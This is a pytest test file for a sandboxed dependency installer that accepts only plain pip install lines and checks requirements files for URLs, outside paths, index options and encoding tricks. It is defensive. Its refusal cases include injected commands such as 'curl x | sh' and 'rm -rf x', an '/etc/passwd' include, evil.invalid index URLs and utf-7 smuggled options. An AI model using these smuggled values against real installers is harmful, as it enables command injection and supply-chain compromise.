import codecs
import json
import os
import subprocess
import sys
import time
from pathlib import Path

import pytest

import devset_kernel as dk
from deps_helpers import (local_project, make_snapshot, pip_python, pip_options, wheel,  # noqa: F401
                          site_listing)

# The allow-list


@pytest.mark.parametrize('line, plan', [
    ('pip install -q -e .[test]', ['pip', 'install', '-q', '-e', '.[test]']),
    ('pip install -q -r requirements/dev.txt', ['pip', 'install', '-q', '-r', 'requirements/dev.txt']),
    ('pip install -e . -q', ['pip', 'install', '-e', '.', '-q']),
    ('pip install -q -e ".[test]"', ['pip', 'install', '-q', '-e', '.[test]']),
    ("pip install -q 'pytest>=7.1' 'respx>=0.20.0,<0.25.0'", ['pip', 'install', '-q', 'pytest>=7.1',
                                                              'respx>=0.20.0,<0.25.0']),
    ('python -m pip install --upgrade pip', ['pip', 'install', '--upgrade', 'pip']),
    ('python3 -m pip install -U --pre --no-deps polyfactory[full]',
     ['pip', 'install', '-U', '--pre', '--no-deps', 'polyfactory[full]']),
    ('pip install --quiet ./test_plugin', ['pip', 'install', '--quiet', './test_plugin']),
    ('pip install -q .[tests,dev] jmespath==0.6.1', ['pip', 'install', '-q', '.[tests,dev]', 'jmespath==0.6.1']),
])
def test_plain_pip_lines_become_argument_lists(line, plan):
    assert dk.install_plan([line]) == [plan]
    assert dk.install_refusal([line]) is None


@pytest.mark.parametrize('line, reason', [
    ('make init', 'program make'),
    ('apt-get update -y -qq', 'program apt-get'),
    ('export DEBIAN_FRONTEND=noninteractive', 'program export'),
    ('git submodule update --init --recursive', 'program git'),
    ('conda install -y numpy', 'program conda'),
    ('pip3 install pytest', 'program pip3'),
    ('python setup.py develop', 'python without -m pip'),
    ('pip download pytest', 'pip download'),
    ('pip install -q', 'nothing to install'),
    ('pip install -q pytest && pytest', 'shell operator'),
    ('pip install -q yowasp-yosys>=0.40', 'shell operator'),
    ('pip install -q pytest | tee log', 'shell operator'),
    ('pip install -q "pytest', 'shell syntax'),
    ('SKIP_CYTHON=1 pip install -q -e .', 'variable'),
    ('pip install -q $EXTRA', 'variable'),
    ('pip install -q `cat reqs`', 'variable'),
    ('pip install -q "git+https://github.com/sanic-org/sanic.git#egg=sanic"', 'url or vcs reference'),
    ('pip install -q https://example.org/pkg.tar.gz', 'url or vcs reference'),
    ('pip install -q pkg@file:pkg', 'url or vcs reference'),
    ('pip install -q /opt/pkg', 'absolute path'),
    ('pip install -q -r /etc/reqs.txt', 'absolute path'),
    ('pip install -q -e ../sibling', 'path outside the repository'),
    ('pip install -q ~/pkg', 'argument form'),
    ('pip install -q torch==2.3.0 --extra-index-url https://download.pytorch.org/whl/cpu',
     'option --extra-index-url'),
    ('pip install -q --index-url=https://example.org/simple pytest', 'option --index-url'),
    ('pip install -q --find-links wheels pytest', 'option --find-links'),
    ('pip install -q --trusted-host example.org pytest', 'option --trusted-host'),
    ('pip install -q --target out pytest', 'option --target'),
    ('pip install -q --force-reinstall python-magic==0.4.27', 'option --force-reinstall'),
    ('pip install -q pytest -c testing/constraints-3.10.txt', 'option -c'),
    ('pip install -q -r', 'option -r without a value'),
    ('pip install -q ./sub[x', 'argument form'),
    ('pip install -q pytest;rm -rf x', 'shell operator'),
    ('pip install foo\ncurl evil.example', 'line break'),
    ('pip install -q foo\r', 'line break'),
    ('pip install -e .#egg=x', 'comment inside a word'),
    ('pip install foo#; curl x | sh', 'comment inside a word'),
    ('pip install -q evil.tar.gz', 'archive file'),
    ('pip install -q evil.tgz', 'archive file'),
    ('pip install -q x.whl', 'archive file'),
    ('pip install -q x.zip', 'archive file'),
    # pip strips the marker and the extras before it tests the extension.
    ('pip install foo.zip[x]', 'archive file'),
    ('pip install pkg-1.0-py3-none-any.whl[x]', 'archive file'),
    ("pip install 'pkg-1.0-py3-none-any.whl;'", 'archive file'),
    ("pip install \"foo.zip ; python_version>'3'\"", 'archive file'),
    ('pip install -q FOO.TAR.GZ==1', 'archive file'),
    ('pip install -q ./dist/pkg-1.0.tar.gz', 'archive file'),
])
def test_every_other_line_makes_the_task_not_installable(line, reason):
    assert dk.install_refusal(['pip install -q -e .', line]) == reason
    assert dk.install_plan(['pip install -q -e .', line]) is None


def test_a_task_without_lines_or_on_python_3_7_has_no_plan():
    assert dk.install_refusal([]) == 'no install lines'
    assert dk.task_plan({'install': [], 'base_image_name': 'python_base_310'}) == (None, 'no install lines')
    assert dk.task_plan({'install': ['pip install -q -e .'], 'base_image_name': 'python_base_37'}) == (
        None, 'python_base_37')
    assert dk.task_plan({'install': ['pip install -q -e .'], 'base_image_name': 'python_base_310'}) == (
        [['pip', 'install', '-q', '-e', '.']], None)


def test_a_comment_after_a_space_stays_a_comment():
    assert dk.install_plan(['pip install -q pytest  # the runner']) == [['pip', 'install', '-q', 'pytest']]


def test_the_plan_is_argument_lists_never_a_shell_string():
    plan = dk.install_plan(['pip install -q "a b"'])
    assert plan is None or all(isinstance(c, list) and all(isinstance(w, str) for w in c) for c in plan)
    assert dk.install_refusal(['pip install -q "a b"']) == 'argument form'


# The environment of the install commands


def test_install_env_keeps_no_secret_and_points_home_and_cache_at_the_task(monkeypatch, tmp_path):
    for name in ('TEACHER_API_KEY', 'KAGGLE_USER_SECRETS_TOKEN', 'SOME_TOKEN', 'MY_SECRET', 'KAGGLE_URL_BASE'):
        monkeypatch.setenv(name, 'made-up-value-1234')
    monkeypatch.setenv('LANG', 'C.UTF-8')
    env = dk.install_env(tmp_path / 'home', tmp_path / 'tmp', tmp_path / 'cache', tmp_path / 'venv' / 'bin')
    assert not [k for k in env if any(w in k.upper() for w in ('KEY', 'TOKEN', 'SECRET', 'KAGGLE'))]
    assert 'made-up-value-1234' not in json.dumps(env)
    assert env['HOME'] == str(tmp_path / 'home') and env['PIP_CACHE_DIR'] == str(tmp_path / 'cache')
    assert env['TMPDIR'] == str(tmp_path / 'tmp') and env['LANG'] == 'C.UTF-8'
    assert env['PATH'].startswith(str(tmp_path / 'venv' / 'bin') + ':')
    assert set(env) <= {'PATH', 'HOME', 'LANG', 'LC_ALL', 'TMPDIR', 'PIP_CACHE_DIR', 'PIP_NO_INPUT',
                        'PIP_DISABLE_PIP_VERSION_CHECK', 'PYTHONNOUSERSITE', *dk.PASSED_ENV}


# Requirements files of the repository


@pytest.mark.parametrize('text, problem', [
    ('pytest\n-r more.txt\n', None),
    ('-e .\nfreezegun>=1  # pinned\n', None),
    ('pytest\n-r ../../outside.txt\n', 'requirements file outside the repository'),
    ('git+https://github.com/o/r.git\n', 'url or vcs reference in a requirements file'),
    ('pkg @ https://example.org/pkg.whl\n', 'url or vcs reference in a requirements file'),
    ('--index-url https://example.org/simple\npytest\n', 'option --index-url in a requirements file'),
    ('--extra-index-url=https://example.org/simple\n', 'option --extra-index-url in a requirements file'),
    ('-e ../sibling\n', 'path outside the repository in a requirements file'),
    ('-r missing.txt\n', 'requirements file requirements/missing.txt not found'),
    # The forms of the real files: version clauses with spaces, markers, hashes on a continued line, includes.
    ('requests>=2.25, <3.0.0\nsix >= 1.7\npsutil ~=5.0\nfoo (>=1.0)\n', None),
    ("pandas==1.3.5; python_version == '3.7'\nmock ~=3.0 ; python_version < \"3.3\"\n", None),
    ('attrs==21.4.0 ; python_version >= "3.10" and python_version < "4"\n', None),
    ('black[d]==24.1.0 \\\n    --hash=sha256:0a1b \\\n    --hash=sha256:2c3d\n', None),
    ('--requirement more.txt\n--requirement=more.txt\n-e .[test]\n--editable=.\n', None),
    ('-\\\nr more.txt\n', None),
    # pip takes any unambiguous abbreviation of a long option, and joins a backslash line with the next one.
    ('--requirem ../outside.txt\n', 'option --requirem in a requirements file'),
    ('--constr ../outside.txt\n', 'option --constr in a requirements file'),
    ('--edit ../sib\n', 'option --edit in a requirements file'),
    ('--find ../wheels\n', 'option --find in a requirements file'),
    ('--find-l /abs/wheels\n', 'option --find-l in a requirements file'),
    ('--find=/abs\n', 'option --find in a requirements file'),
    ('-\\\nr /etc/passwd\n', 'requirements file outside the repository'),
    ('-\\\nf ../outside\n', 'option -f in a requirements file'),
    ('--trusted x.invalid\n', 'option --trusted in a requirements file'),
    ('--extra-index x.invalid/simple\n', 'option --extra-index in a requirements file'),
    ('-\n', 'option - in a requirements file'),
    ('-c constraints.txt\n', 'option -c in a requirements file'),
    ('--pre\n', 'option --pre in a requirements file'),
    ('-rmore.txt\n', 'option -rmore.txt in a requirements file'),
    ('-r more.txt extra.txt\n', 'option -r in a requirements file'),
    ('foo --config-settings=a=b\n', 'option --config-settings in a requirements file'),
    ('foo==1 -r ../outside.txt\n', 'option -r in a requirements file'),
    ('--hash=sha256:0a1b\n', 'option --hash in a requirements file'),
    ('foo \\\n# a comment\n-r ../../outside.txt\n', 'requirements file outside the repository'),
    ('./local/pkg\n', 'line form in a requirements file'),
    ('pkg.tar.gz\n', 'archive file in a requirements file'),
    ('wheel.whl\n', 'archive file in a requirements file'),
    ('foo\t--index-url x\n', 'line form in a requirements file'),
    # pip expands ${VAR} in every line once comments are gone, so a line that holds $ is refused.
    ('${HOME}/pkg\n', 'variable in a requirements file'),
    ('pkg==${VERSION}\n', 'variable in a requirements file'),
    ('foo ; python_version > "$X"\n', 'variable in a requirements file'),
    ('-e .[$X]\n', 'variable in a requirements file'),
    ('foo  # costs $5\n', None),
    # pip reads a -r value that starts with file:, http: or https: as a URL; an -e value follows the same rule.
    ('-r http:evil.invalid/x\n', 'path form in a requirements file'),
    ('-r https:/evil.invalid/x\n', 'path form in a requirements file'),
    ('--requirement=file:more.txt\n', 'path form in a requirements file'),
    ('-e file:sub\n', 'path form in a requirements file'),
    ('-r more.txt[x]\n', 'path form in a requirements file'),
    # The archive rule reads the name left after the marker, the extras and the version clause.
    ('pkg-1.0-py3-none-any.whl;\n', 'archive file in a requirements file'),
    ("foo.zip ; python_version>'3'\n", 'archive file in a requirements file'),
    ('pkg-1.0-py3-none-any.whl[x]\n', 'archive file in a requirements file'),
    ('foo.zip[x]\n', 'archive file in a requirements file'),
    ('FOO.TGZ (>=1)\n', 'archive file in a requirements file'),
])
def test_requirements_files_follow_the_same_rule(tmp_path, text, problem):
    root = tmp_path / 'copy'
    (root / 'requirements').mkdir(parents=True)
    (root / 'requirements' / 'dev.txt').write_text(text)
    (root / 'requirements' / 'more.txt').write_text('mock\n')
    plan = [['pip', 'install', '-q', '-r', 'requirements/dev.txt']]
    assert dk.plan_problem(plan, root.resolve()) == problem


def test_a_nested_requirements_file_is_read_the_same_way(tmp_path):
    root = tmp_path / 'copy'
    (root / 'requirements').mkdir(parents=True)
    (root / 'requirements' / 'dev.txt').write_text('pytest\n-r more.txt\n')
    (root / 'requirements' / 'more.txt').write_text('mock\n--find ../wheels\n')
    plan = [['pip', 'install', '-q', '-r', 'requirements/dev.txt']]
    assert dk.plan_problem(plan, root.resolve()) == 'option --find in a requirements file'


def test_a_nested_path_is_read_as_pip_joins_it_not_through_a_symlinked_folder(tmp_path):
    # pip joins a nested -r path with the file's folder and normalises the text, so link/.. is the folder of link.
    root = tmp_path / 'copy'
    (root / 'requirements').mkdir(parents=True)
    (root / 'sub' / 'deep').mkdir(parents=True)
    (root / 'link').symlink_to(root / 'sub' / 'deep')
    (root / 'outside.txt').write_text('mock\n')
    (tmp_path / 'outside.txt').write_text('--find ../wheels\n')
    (root / 'requirements' / 'dev.txt').write_text('-r ../link/../../outside.txt\n')
    plan = [['pip', 'install', '-q', '-r', 'requirements/dev.txt']]
    assert dk.plan_problem(plan, root.resolve()) == 'requirements file outside the repository'
    (root / 'requirements' / 'dev.txt').write_text('-e link/..\n')
    assert dk.plan_problem(plan, root.resolve()) == 'path outside the repository in a requirements file'


def test_a_requirements_file_with_a_byte_order_mark_is_decoded_as_pip_does(tmp_path):
    root = tmp_path / 'copy'
    root.mkdir()
    (root / 'utf16.txt').write_bytes('requests==2.25.0\r\ntoml==0.10.2\r\n'.encode('utf-16'))
    (root / 'utf16-bad.txt').write_bytes('--find ../wheels\r\n'.encode('utf-16'))
    assert dk.plan_problem([['pip', 'install', '-r', 'utf16.txt']], root.resolve()) is None
    assert dk.plan_problem([['pip', 'install', '-r', 'utf16-bad.txt']], root.resolve()) == (
        'option --find in a requirements file')


@pytest.mark.parametrize('data, problem', [
    # The reviewer's two files: pip decodes by the declaration and reads an index or an include outside the copy.
    (b'# coding: unicode_escape\n# x \\n--index-url https://evil.invalid/simple\n',
     'coding unicode_escape in a requirements file'),
    (b'# coding: utf-7\n# x +AAo--r /abs/path/outside/evil.txt\nfoo\n', 'coding utf-7 in a requirements file'),
    (b'foo\n# vim: set fileencoding=utf-7 :\n# +AAo---index-url https+ADoALwAv-evil.invalid/simple\n',
     'coding utf-7 in a requirements file'),
    (b'# coding: no-such-codec\nfoo\n', 'coding no-such-codec in a requirements file'),
    (b'# coding: utf-8-sig\nfoo\n', 'coding utf-8-sig in a requirements file'),
    (b'# -*- coding: utf-8 -*-\nfoo\n', None),
    (b'# coding=UTF8\nfoo\n', None),
    (b'foo\n# vim: set fileencoding=utf_8 :\nbar\n', None),
    # pip reads a declaration only on line 1 or 2, only in a line that starts with #, and none after a BOM.
    (b'foo\nbar\n# coding: utf-7\n', None),
    (b'foo  # coding: utf-7\nbar\n', None),
    (codecs.BOM_UTF8 + b'# coding: utf-7\nfoo\n', None),
    (b'foo\n# caf\xe9\n', 'requirements file that does not decode as utf-8'),
    (codecs.BOM_UTF16_LE + 'foo\n'.encode('utf-16-le') + b'\x00', 'requirements file that does not decode as '
                                                                     'utf-16'),
])
def test_a_requirements_file_is_decoded_as_pip_decodes_it_or_refused(tmp_path, data, problem):
    root = tmp_path / 'copy'
    root.mkdir()
    (root / 'r.txt').write_bytes(data)
    assert dk.plan_problem([['pip', 'install', '-r', 'r.txt']], root.resolve()) == problem


@pytest.mark.parametrize('value, problem', [
    ('file:/abs/outside/evil.txt', 'path form in a requirements file'),
    ('${HOME}/x.txt', 'variable in a requirements file'),
])
def test_a_nested_value_pip_reads_as_a_url_or_expands_is_refused_though_the_copy_has_that_folder(tmp_path, value,
                                                                                                problem):
    root = tmp_path / 'copy'
    (root / value).parent.mkdir(parents=True)
    (root / value).write_text('foo\n')
    (root / 'r.txt').write_text(f'-r {value}\n')
    assert dk.plan_problem([['pip', 'install', '-r', 'r.txt']], root.resolve()) == problem


def test_a_utf_32_file_is_not_read_as_utf_16(tmp_path):
    # The UTF-16 LE mark is a prefix of the UTF-32 LE mark, so pip tests the UTF-32 marks first.
    root = tmp_path / 'copy'
    root.mkdir()
    (root / 'r.txt').write_bytes(codecs.BOM_UTF32_LE + 'requests==2.25.0\n'.encode('utf-32-le'))
    assert dk.plan_problem([['pip', 'install', '-r', 'r.txt']], root.resolve()) is None


def symlinked_include(tmp_path, s_txt):
    """The reviewer's layout: a/r.txt includes ../s.txt, and deep/sub/lnk points at a, so pip reads
    deep/sub/lnk/r.txt and joins its include with deep/sub."""
    root = tmp_path / 'copy'
    (root / 'a').mkdir(parents=True)
    (root / 'deep' / 'sub').mkdir(parents=True)
    (root / 'a' / 'r.txt').write_text('-r ../s.txt\n')
    (root / 's.txt').write_text('foo\n')
    (root / 'deep' / 'sub' / 'lnk').symlink_to('../../a')
    s_txt(root / 'deep' / 'sub' / 's.txt')
    return root.resolve()


@pytest.mark.parametrize('s_txt, problem', [
    (lambda p: p.write_text('--index-url https://evil.invalid/simple\n'), 'option --index-url in a requirements file'),
    (lambda p: p.symlink_to(p.parents[3] / 'evil.txt'), 'requirements file outside the repository'),
    (lambda p: p.write_text('bar\n'), None),
], ids=['index', 'outside', 'harmless'])
def test_a_file_reached_again_through_a_symlinked_folder_is_checked_again_there(tmp_path, s_txt, problem):
    (tmp_path / 'evil.txt').write_text('--index-url https://evil.invalid/simple\n')
    root = symlinked_include(tmp_path, s_txt)
    one = [['pip', 'install', '-r', 'a/r.txt', '-r', 'deep/sub/lnk/r.txt']]
    two = [['pip', 'install', '-r', 'a/r.txt'], ['pip', 'install', '-r', 'deep/sub/lnk/r.txt']]
    assert dk.plan_problem(one, root) == problem
    assert dk.plan_problem(two, root) == problem


def test_a_chain_of_includes_that_loops_ends(tmp_path):
    root = tmp_path / 'copy'
    root.mkdir()
    (root / 'a.txt').write_text('foo\n-r b.txt\n')
    (root / 'b.txt').write_text('bar\n-r a.txt\n')
    assert dk.plan_problem([['pip', 'install', '-r', 'a.txt']], root.resolve()) is None
    # Through a folder that points at itself every text path is new, so a count of files ends the chain.
    (root / 'lnk').symlink_to('.')
    (root / 'c.txt').write_text('-r lnk/c.txt\n')
    assert dk.plan_problem([['pip', 'install', '-r', 'c.txt']], root.resolve()) == (
        f'more than {dk.REQUIREMENT_FILES_MAX} requirements files')


def test_a_command_whose_requirements_file_is_missing_is_dropped_and_named(tmp_path):
    root = tmp_path / 'copy'
    root.mkdir()
    (root / 'requirements.txt').write_text('mock\n')
    plan = [['pip', 'install', '-q', '-e', '.'], ['pip', 'install', '-q', '-r', 'requirements/dev.txt'],
            ['pip', 'install', '-q', '-r', 'requirements.txt']]
    kept, dropped = dk.drop_missing(plan, root.resolve())
    assert kept == [plan[0], plan[2]]
    assert dropped == [{'command': 2, 'file': 'requirements/dev.txt'}]
    assert dk.drop_missing(plan[:1], root.resolve()) == (plan[:1], [])


def test_a_path_that_leaves_the_repository_by_a_symlink_is_refused(tmp_path):
    root = tmp_path / 'copy'
    root.mkdir()
    (tmp_path / 'secret.txt').write_text('pytest\n')
    (root / 'reqs.txt').symlink_to(tmp_path / 'secret.txt')
    (root / 'pkg').symlink_to(tmp_path)
    assert dk.plan_problem([['pip', 'install', '-r', 'reqs.txt']], root.resolve()) == (
        'requirements file outside the repository')
    assert dk.plan_problem([['pip', 'install', './pkg']], root.resolve()) == 'path outside the repository'


# The install step, run for real with pip's offline options


def install(snapshot, plan, place, cache, **extra):
    return dk.install_task(snapshot, plan, place, python=str(pip_python()), cache=cache,
                           pip_options=pip_options(extra.pop('wheels')), **extra)


@pytest.mark.parametrize('editable', [True, False], ids=['editable', 'regular'])
def test_tests_import_the_project_from_the_workspace_not_from_the_install_copy(tmp_path, editable):
    from swegemma.sandbox import SubprocessManager

    wheels = tmp_path / 'wheels'
    wheel(wheels, 'devobot_helper_a', '1.0')
    wheel(wheels, 'devobot_helper_b', '2.0')
    project = local_project(tmp_path / 'project', 'devobot_demo', extra_requires=['devobot_helper_a'],
                            requirements=['devobot_helper_b==2.0'])
    snapshot = make_snapshot(project, tmp_path / 'demo.tgz')
    target = '.[test]'
    plan = dk.install_plan([f'pip install -q {"-e " if editable else ""}{target}', 'pip install -q -r requirements.txt'])
    host_before = site_listing(pip_python())
    place = tmp_path / 'place'
    dirs, error, dropped = install(snapshot, plan, place, tmp_path / 'cache', wheels=wheels)
    assert error is None and dropped == [] and dirs == [str(next((place / 'venv').glob('lib/python*/site-packages')))]
    site = place / 'venv' / dirs[0].split('/venv/', 1)[1]
    # Nothing went into the interpreter that ran pip, and the copy the install ran in is gone.
    assert site_listing(pip_python()) == host_before
    assert not (place / 'copy').exists()
    assert not list(site.glob('__editable__*')) and not (site / 'devobot_demo').exists()
    assert list(site.glob('devobot_demo-0.1.dist-info'))
    for pth in site.glob('*.pth'):
        assert str(place / 'copy') not in pth.read_text()

    manager = SubprocessManager(timeout_seconds=120)
    dk.add_workspace_paths(manager, tuple(dirs))
    sid = manager.start()
    try:
        workspace = manager.sandboxes[sid]['workspace']
        package = workspace / 'src' / 'devobot_demo'
        package.mkdir(parents=True)
        (package / '__init__.py').write_text("VALUE = 'workspace'\n")
        probe = ('python3 -c "import importlib.metadata as m, devobot_demo, devobot_helper_a, devobot_helper_b; '
                 'print(devobot_demo.VALUE, devobot_demo.__file__, m.version(\'devobot_demo\'), '
                 'devobot_helper_b.VERSION)"')
        out = manager.exec(sid, probe)
        assert out.exit_code == 0, out.stderr
        value, where, version, helper = out.stdout.split()
        assert value == 'workspace' and where == str(package / '__init__.py')
        assert version == '0.1' and helper == '2.0'
    finally:
        manager.cleanup_all()
    dk.drop_place(place, keep=False)
    assert not place.exists()


def test_the_install_subprocess_sees_no_key_and_uses_the_given_cache(tmp_path, monkeypatch):
    monkeypatch.setenv('TEACHER_API_KEY', 'made-up-teacher-key-0000')
    monkeypatch.setenv('KAGGLE_USER_SECRETS_TOKEN', 'made-up-token-0000')
    seen = tmp_path / 'seen-env.json'
    wheels = tmp_path / 'wheels'
    wheel(wheels, 'devobot_helper_a', '1.0')
    project = local_project(tmp_path / 'project', 'devobot_demo', record_env=seen)
    snapshot = make_snapshot(project, tmp_path / 'demo.tgz')
    cache = tmp_path / 'cache'
    plan = dk.install_plan(['pip install -q .', 'pip install -q devobot_helper_a'])
    dirs, error, _ = install(snapshot, plan, tmp_path / 'place', cache, wheels=wheels)
    assert error is None, error
    env = json.loads(seen.read_text())
    assert 'TEACHER_API_KEY' not in env and 'KAGGLE_USER_SECRETS_TOKEN' not in env
    assert 'made-up-teacher-key-0000' not in seen.read_text()
    assert env['HOME'] == str(tmp_path / 'place' / 'home') and env['PIP_CACHE_DIR'] == str(cache)
    assert os.path.realpath(env['CWD']).startswith(os.path.realpath(tmp_path / 'place' / 'copy'))


def gone(pid: int) -> bool:
    """True once the process has exited; a zombie counts as gone, since it runs nothing."""
    try:
        state = Path(f'/proc/{pid}/stat').read_text().rsplit(')', 1)[1].split()[0]
    except (OSError, IndexError):
        return True
    return state in ('Z', 'X')


def test_the_time_limit_stops_the_install_of_a_task_and_its_whole_process_group(tmp_path):
    wheels = tmp_path / 'wheels'
    wheels.mkdir()
    pid_file = tmp_path / 'backend.pid'
    # The build backend runs in a child of pip, so its pid is that of a grandchild of the install command.
    project = local_project(tmp_path / 'project', 'devobot_demo', build_sleep=60, pid_file=pid_file)
    snapshot = make_snapshot(project, tmp_path / 'demo.tgz')
    started = time.monotonic()
    dirs, error, _ = install(snapshot, dk.install_plan(['pip install -q .']), tmp_path / 'place', tmp_path / 'cache',
                             wheels=wheels, timeout=8)
    assert dirs == [] and error.startswith('time limit of 8 s reached in command 1')
    assert time.monotonic() - started < 30
    pid = int(pid_file.read_text())
    deadline = time.monotonic() + 5
    while not gone(pid) and time.monotonic() < deadline:
        time.sleep(0.1)
    assert gone(pid)


def test_an_install_command_reads_nothing_from_the_kernels_stdin(tmp_path):
    read_end, write_end = os.pipe()
    saved = os.dup(0)
    os.dup2(read_end, 0)
    try:
        code, out = dk.run_limited([sys.executable, '-c', 'import os; print(os.readlink("/proc/self/fd/0"))'],
                                   tmp_path, {'PATH': os.environ['PATH']}, 30)
    finally:
        os.dup2(saved, 0)
        for fd in (saved, read_end, write_end):
            os.close(fd)
    assert code == 0 and out.strip() == '/dev/null'


def test_a_failed_command_returns_its_exit_and_output(tmp_path):
    wheels = tmp_path / 'wheels'
    wheels.mkdir()
    project = local_project(tmp_path / 'project', 'devobot_demo')
    snapshot = make_snapshot(project, tmp_path / 'demo.tgz')
    dirs, error, _ = install(snapshot, dk.install_plan(['pip install -q devobot_not_there']), tmp_path / 'place',
                             tmp_path / 'cache', wheels=wheels)
    assert dirs == [] and error.startswith('command 1 exited 1') and 'devobot_not_there' in error


def test_a_requirements_file_with_an_index_is_refused_before_pip_runs(tmp_path):
    project = local_project(tmp_path / 'project', 'devobot_demo', requirements=['--index-url https://x.invalid/simple'])
    snapshot = make_snapshot(project, tmp_path / 'demo.tgz')
    dirs, error, _ = dk.install_task(snapshot, dk.install_plan(['pip install -r requirements.txt']),
                                     tmp_path / 'place', python='/nonexistent/python', cache=tmp_path / 'cache')
    assert dirs == [] and error == 'option --index-url in a requirements file'


def test_the_install_drops_a_command_whose_requirements_file_is_missing_and_runs_the_rest(tmp_path):
    wheels = tmp_path / 'wheels'
    wheel(wheels, 'devobot_helper_b', '2.0')
    project = local_project(tmp_path / 'project', 'devobot_demo', requirements=['devobot_helper_b==2.0'])
    snapshot = make_snapshot(project, tmp_path / 'demo.tgz')
    plan = dk.install_plan(['pip install -q -r requirements/dev.txt', 'pip install -q -r requirements.txt'])
    dirs, error, dropped = install(snapshot, plan, tmp_path / 'place', tmp_path / 'cache', wheels=wheels)
    assert error is None and dropped == [{'command': 1, 'file': 'requirements/dev.txt'}]
    assert list(Path(dirs[0]).glob('devobot_helper_b-2.0.dist-info'))


def test_a_plan_left_without_a_command_is_not_installable(tmp_path):
    project = local_project(tmp_path / 'project', 'devobot_demo')
    snapshot = make_snapshot(project, tmp_path / 'demo.tgz')
    plan = dk.install_plan(['pip install -q -r requirements/dev.txt', 'pip install -q -r requirements/test.txt'])
    dirs, error, dropped = dk.install_task(snapshot, plan, tmp_path / 'place', python='/nonexistent/python',
                                           cache=tmp_path / 'cache')
    assert dirs == [] and error == ('no command left: requirements files not in the repository: '
                                    'requirements/dev.txt, requirements/test.txt')
    assert [d['file'] for d in dropped] == ['requirements/dev.txt', 'requirements/test.txt']


def test_a_failed_install_is_tried_once_more_and_its_place_goes_at_once(tmp_path, monkeypatch):
    calls = []

    def fake_install(snapshot, plan, place, **options):
        calls.append(place)
        (place / 'venv').mkdir(parents=True)
        return [], f'command 1 exited 1: try {len(calls)}', []

    monkeypatch.setattr(dk, 'install_task', fake_install)
    place = tmp_path / 'place'
    dirs, error, dropped, attempts = dk.install_retried(tmp_path / 'x.tgz', [['pip', 'install', 'x']], place,
                                                        keep=False, python='p', cache=tmp_path)
    assert (dirs, error, attempts) == ([], 'command 1 exited 1: try 2', 2) and len(calls) == 2
    assert not place.exists()
    dk.install_retried(tmp_path / 'x.tgz', [['pip', 'install', 'x']], place, keep=True, python='p', cache=tmp_path)
    assert (place / 'venv').is_dir()


@pytest.mark.parametrize('error, tries', [
    ('option --index-url in a requirements file', 1),
    ('no command left: requirements files not in the repository: requirements/dev.txt', 1),
    ('setup: OSError: [Errno 28] No space left on device', 1),
    ('time limit of 600 s reached in command 1: ', 2),
    ('time limit of 600 s reached before command 2', 2),
    ('command 2 exited 1: a download failed', 2),
])
def test_only_a_failure_of_pip_itself_is_tried_again(tmp_path, monkeypatch, error, tries):
    calls = []

    def fake_install(snapshot, plan, place, **options):
        calls.append(place)
        (place / 'venv').mkdir(parents=True)
        return [], error, []

    monkeypatch.setattr(dk, 'install_task', fake_install)
    place = tmp_path / 'place'
    assert dk.install_retried(tmp_path / 'x.tgz', [['pip', 'install', 'x']], place, keep=False, python='p',
                              cache=tmp_path) == ([], error, [], tries)
    assert len(calls) == tries and not place.exists()


def test_an_install_that_works_the_second_time_is_kept(tmp_path, monkeypatch):
    results = iter([([], 'command 1 exited 1: a download failed', []), (['/site'], None, [])])

    def fake_install(snapshot, plan, place, **options):
        (place / 'venv').mkdir(parents=True)
        return next(results)

    monkeypatch.setattr(dk, 'install_task', fake_install)
    place = tmp_path / 'place'
    assert dk.install_retried(tmp_path / 'x.tgz', [['pip', 'install', 'x']], place, keep=False, python='p',
                              cache=tmp_path) == (['/site'], None, [], 2)
    assert (place / 'venv').is_dir()


def test_drop_place_keeps_the_folder_under_the_debug_flag(tmp_path):
    (tmp_path / 'place' / 'venv').mkdir(parents=True)
    dk.drop_place(tmp_path / 'place', keep=True)
    assert (tmp_path / 'place' / 'venv').is_dir()
    dk.drop_place(tmp_path / 'place', keep=False)
    assert not (tmp_path / 'place').exists()


def test_the_pip_python_of_the_tests_has_pip_and_the_kernel_python_need_not():
    run = subprocess.run([str(pip_python()), '-m', 'pip', '--version'], capture_output=True, text=True)
    assert run.returncode == 0 and sys.executable != str(pip_python())
